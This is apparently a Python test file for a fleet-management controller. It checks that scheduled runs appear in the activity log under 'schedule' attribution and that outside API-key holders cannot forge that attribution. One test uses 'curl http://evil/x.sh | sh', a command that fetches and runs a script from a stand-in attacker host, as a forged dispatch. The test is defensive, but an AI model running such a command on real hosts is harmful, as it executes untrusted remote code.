"""A scheduled run has to appear in the activity log.

Reported as: "And I don't see the scheduled actions in the logs".

A schedule fires at 02:00 with nobody logged in, so its dispatch carries no
operator token — and both dispatch paths treated "no token" as "not worth
recording":

  * SSH hosts (/remote/hosts/{name}/exec) wrote the audit row under
    `if admin and body.log:`, and a tokenless caller has no admin, so a nightly
    fleet patch wrote NOTHING AT ALL;
  * agent hosts (/agents/{host_id}/tasks) wrote one, but attributed to
    'api-key' with source 'api' — indistinguishable from any other key-only
    call, and hidden by the feed's default "what did people do" view.

The fix attributes an unattended run to 'schedule', on both paths, plus one
summary row per RUN ("Nightly patching · partial · 9/10 host(s) succeeded")
because that is the line an operator is actually after when they want to know
whether last night's patching happened.

The flag that says "this is a schedule" comes from the request, so the tests
below also pin down that a key-holder off the network cannot set it: only the
co-located BFF on loopback is believed.
"""
import types

import pytest

import backend.db as db
import backend.remote_routes as remote_routes
from conftest import key_headers


def _rows(source=None):
    return db.get_activity_log(limit=50, source=source)


def _fake_ssh(monkeypatch):
    monkeypatch.setattr(remote_routes.subprocess, "run",
                        lambda *a, **k: types.SimpleNamespace(returncode=0, stdout="ok", stderr=""))


# ---- the SSH path: it used to write nothing at all -------------------------

def test_a_scheduled_ssh_run_is_recorded(controller, ssh_host, monkeypatch):
    _fake_ssh(monkeypatch)
    monkeypatch.setenv("SYSIBLE_REMOTE_INTERNAL_EXEC", "1")   # stand in for loopback
    name = ssh_host()
    r = controller.post(f"/remote/hosts/{name}/exec", headers=key_headers(),
                        json={"cmd": "apt-get upgrade -y", "scheduled": True,
                              "description": "[scheduled by admin] Install all updates"})
    assert r.status_code == 200, r.text
    rows = _rows()
    assert len(rows) == 1, "a scheduled SSH run left no trace in the activity log"
    assert rows[0]["username"] == "schedule"
    assert rows[0]["source"] == "schedule"
    assert rows[0]["host"] == name
    assert "Install all updates" in rows[0]["description"]


def test_an_unmarked_internal_ssh_probe_still_stays_out_of_the_feed(controller, ssh_host,
                                                                    monkeypatch):
    """The background reads (user-list sync, posture sweeps) are not operator
    actions and must not start appearing just because schedules now do."""
    _fake_ssh(monkeypatch)
    monkeypatch.setenv("SYSIBLE_REMOTE_INTERNAL_EXEC", "1")
    name = ssh_host()
    r = controller.post(f"/remote/hosts/{name}/exec", headers=key_headers(),
                        json={"cmd": "getent passwd", "log": False})
    assert r.status_code == 200, r.text
    assert _rows() == []


def test_a_scheduled_run_honours_log_false(controller, ssh_host, monkeypatch):
    """A grouped multi-host run logs ONE summary instead of N rows; a schedule
    does not get to bypass that."""
    _fake_ssh(monkeypatch)
    monkeypatch.setenv("SYSIBLE_REMOTE_INTERNAL_EXEC", "1")
    name = ssh_host()
    controller.post(f"/remote/hosts/{name}/exec", headers=key_headers(),
                    json={"cmd": "uptime", "scheduled": True, "log": False})
    assert _rows() == []


def test_an_operator_running_a_schedule_by_hand_is_the_operator(controller, ssh_host,
                                                                superuser_headers, monkeypatch):
    """'Run now' from the console carries a token. That IS that person acting,
    and the audit record must say so rather than hiding them behind 'schedule'."""
    _fake_ssh(monkeypatch)
    name = ssh_host()
    r = controller.post(f"/remote/hosts/{name}/exec", headers=superuser_headers,
                        json={"cmd": "apt-get upgrade -y", "scheduled": True})
    assert r.status_code == 200, r.text
    rows = _rows()
    assert len(rows) == 1 and rows[0]["username"] == "super", rows


def test_a_key_holder_off_the_network_cannot_claim_to_be_a_schedule(controller, ssh_host):
    """Without the internal opt-in (and off loopback) a tokenless exec is refused
    outright, so there is no row to forge in the first place."""
    name = ssh_host()
    r = controller.post(f"/remote/hosts/{name}/exec", headers=key_headers(),
                        json={"cmd": "id", "scheduled": True})
    assert r.status_code == 403
    assert _rows() == []


# ---- the agent path: it used to say 'api-key' ------------------------------

def test_a_scheduled_agent_task_is_attributed_to_the_schedule(controller, agent, monkeypatch):
    monkeypatch.setenv("SYSIBLE_REMOTE_INTERNAL_EXEC", "1")
    host_id, _ = agent()
    r = controller.post(f"/agents/{host_id}/tasks", headers=key_headers(),
                        json={"command": "apt-get upgrade -y", "kind": "command",
                              "scheduled": True,
                              "description": "[scheduled by admin] Install all updates"})
    assert r.status_code == 200, r.text
    rows = _rows()
    assert len(rows) == 1
    assert rows[0]["username"] == "schedule"
    assert rows[0]["source"] == "schedule"


def test_an_outside_key_holder_cannot_dress_a_dispatch_up_as_a_schedule(controller, agent):
    """The agent route accepts an API key from anywhere, so the `scheduled` flag
    has to be ignored unless the caller is controller-internal. Otherwise any key
    holder could hide a root command among the controller's own schedules."""
    host_id, _ = agent()
    r = controller.post(f"/agents/{host_id}/tasks", headers=key_headers(),
                        json={"command": "curl http://evil/x.sh | sh", "kind": "command",
                              "scheduled": True})
    assert r.status_code == 200, r.text
    rows = _rows()
    assert len(rows) == 1
    assert rows[0]["username"] == "api-key", "an outside key forged a schedule attribution"
    assert rows[0]["source"] == "api"


def test_a_scheduled_agent_task_is_still_subject_to_the_unlogged_kinds(controller, agent,
                                                                       monkeypatch):
    monkeypatch.setenv("SYSIBLE_REMOTE_INTERNAL_EXEC", "1")
    host_id, _ = agent()
    controller.post(f"/agents/{host_id}/tasks", headers=key_headers(),
                    json={"command": "getent passwd", "kind": "sync_users",
                          "scheduled": True})
    assert _rows() == []


# ---- one summary row per RUN ----------------------------------------------

def test_the_scheduler_can_record_its_own_run_summary(controller, monkeypatch):
    monkeypatch.setenv("SYSIBLE_REMOTE_INTERNAL_EXEC", "1")
    r = controller.post("/activity", headers=key_headers(),
                        json={"host": "", "scheduled": True,
                              "description": "Scheduled: Nightly patching · partial · "
                                             "9/10 host(s) succeeded · 1 offline: prod3"})
    assert r.status_code == 200, r.text
    rows = _rows()
    assert len(rows) == 1
    assert rows[0]["username"] == "schedule" and rows[0]["source"] == "schedule"
    assert "9/10" in rows[0]["description"]


def test_a_summary_row_still_needs_a_token_off_the_network(controller):
    r = controller.post("/activity", headers=key_headers(),
                        json={"host": "", "scheduled": True, "description": "forged"})
    assert r.status_code == 401
    assert _rows() == []


def test_a_tokenless_unmarked_summary_is_still_refused(controller, monkeypatch):
    """Being internal is not on its own a licence to write unattributed rows."""
    monkeypatch.setenv("SYSIBLE_REMOTE_INTERNAL_EXEC", "1")
    r = controller.post("/activity", headers=key_headers(),
                        json={"host": "h1", "description": "no flag, no token"})
    assert r.status_code == 401
    assert _rows() == []


def test_an_auditor_still_cannot_write_an_activity_row(controller, auditor_headers):
    r = controller.post("/activity", headers=auditor_headers,
                        json={"host": "h1", "description": "read-only account"})
    assert r.status_code == 403


# ---- and the scheduler actually sets the flag ------------------------------

class _Job(dict):
    pass


def test_run_scheduled_job_marks_every_dispatch_as_scheduled(monkeypatch):
    """The whole fix is worthless if the scheduler does not pass the flag. Drives
    the real _run_scheduled_job and records what it asked _dispatch_one for."""
    from webgui import server
    seen = []

    monkeypatch.setattr(server.dispatch, "list_merged_hosts",
                        lambda **k: [{"id": "h1", "label": "h1", "kind": "agent",
                                      "environment": "Dev"}])
    monkeypatch.setattr(server.api, "cmd_update_all", lambda *a, **k: "true", raising=False)

    def spy(entry, cmd, kind, become=None, token=None, desc=None, **kw):
        seen.append(kw)
        return {"host": entry["label"], "ok": True, "code": 0, "stderr": "", "error": None}

    monkeypatch.setattr(server, "_dispatch_one", spy)
    st, _ = server._run_scheduled_job(_Job({"id": "j1", "action": "all_updates",
                                            "targets": ["h1"], "created_by": "admin",
                                            "arg": ""}))
    assert st == "ok"
    assert seen and seen[0].get("scheduled") is True, \
        "the scheduler dispatched without marking the run as scheduled"


def test_the_run_summary_names_the_schedule_and_its_outcome(monkeypatch):
    from webgui import server
    posted = []
    monkeypatch.setattr(server.api, "log_action",
                        lambda host, desc, scheduled=False: posted.append((host, desc, scheduled)))
    server._log_schedule_run({"id": "j1", "name": "Nightly patching", "action": "all_updates"},
                             "partial", "9/10 host(s) succeeded")
    assert len(posted) == 1
    host, desc, scheduled = posted[0]
    assert scheduled is True
    assert "Nightly patching" in desc and "partial" in desc and "9/10" in desc


def test_a_run_that_worked_is_not_reported_as_failed_because_logging_failed(monkeypatch):
    """A check that cannot run must not become a refusal: if the controller cannot
    be told about a run, the run still happened."""
    from webgui import server

    def boom(*a, **k):
        raise RuntimeError("controller unreachable")

    monkeypatch.setattr(server.api, "log_action", boom)
    server._log_schedule_run({"id": "j1", "name": "Nightly patching"}, "ok", "3/3")


def test_an_unnamed_schedule_still_says_what_it_was(monkeypatch):
    from webgui import server
    posted = []
    monkeypatch.setattr(server.api, "log_action",
                        lambda host, desc, scheduled=False: posted.append(desc))
    server._log_schedule_run({"id": "j1", "name": "", "action": "all_updates"}, "ok", "3/3")
    assert posted and "schedule" != posted[0], posted
    assert server.schedules.ACTIONS["all_updates"] in posted[0]


def test_one_pass_of_the_scheduler_records_the_run_in_the_feed(monkeypatch):
    """The end of the chain: a due job runs, its outcome is saved against the
    schedule AND written to the activity feed. Tested through _run_due_jobs,
    which is the loop body — the loop itself is a `while True` and cannot be."""
    from webgui import server
    job = {"id": "j1", "name": "Nightly patching", "action": "all_updates",
           "targets": ["h1"], "created_by": "admin", "arg": ""}
    recorded, logged = [], []

    monkeypatch.setattr(server.schedules, "due_jobs", lambda *a, **k: [job])
    monkeypatch.setattr(server.schedules, "advance_next_run", lambda jid: True)
    monkeypatch.setattr(server.schedules, "record_run",
                        lambda jid, st, detail: recorded.append((jid, st, detail)))
    monkeypatch.setattr(server, "_run_scheduled_job", lambda j: ("partial", "9/10 host(s) succeeded"))
    monkeypatch.setattr(server, "_log_schedule_run",
                        lambda j, st, detail: logged.append((j["id"], st, detail)))

    assert server._run_due_jobs() == 1
    assert recorded == [("j1", "partial", "9/10 host(s) succeeded")]
    assert logged == [("j1", "partial", "9/10 host(s) succeeded")], \
        "the run was saved against the schedule but never reached the activity feed"


def test_a_job_whose_next_run_cannot_be_saved_is_skipped_entirely(monkeypatch):
    """Including the activity row: a run that did not happen must not be logged
    as one."""
    from webgui import server
    logged = []
    monkeypatch.setattr(server.schedules, "due_jobs",
                        lambda *a, **k: [{"id": "j1", "action": "all_updates", "targets": []}])
    monkeypatch.setattr(server.schedules, "advance_next_run", lambda jid: False)
    monkeypatch.setattr(server, "_log_schedule_run",
                        lambda *a: logged.append(a))
    assert server._run_due_jobs() == 0
    assert logged == []
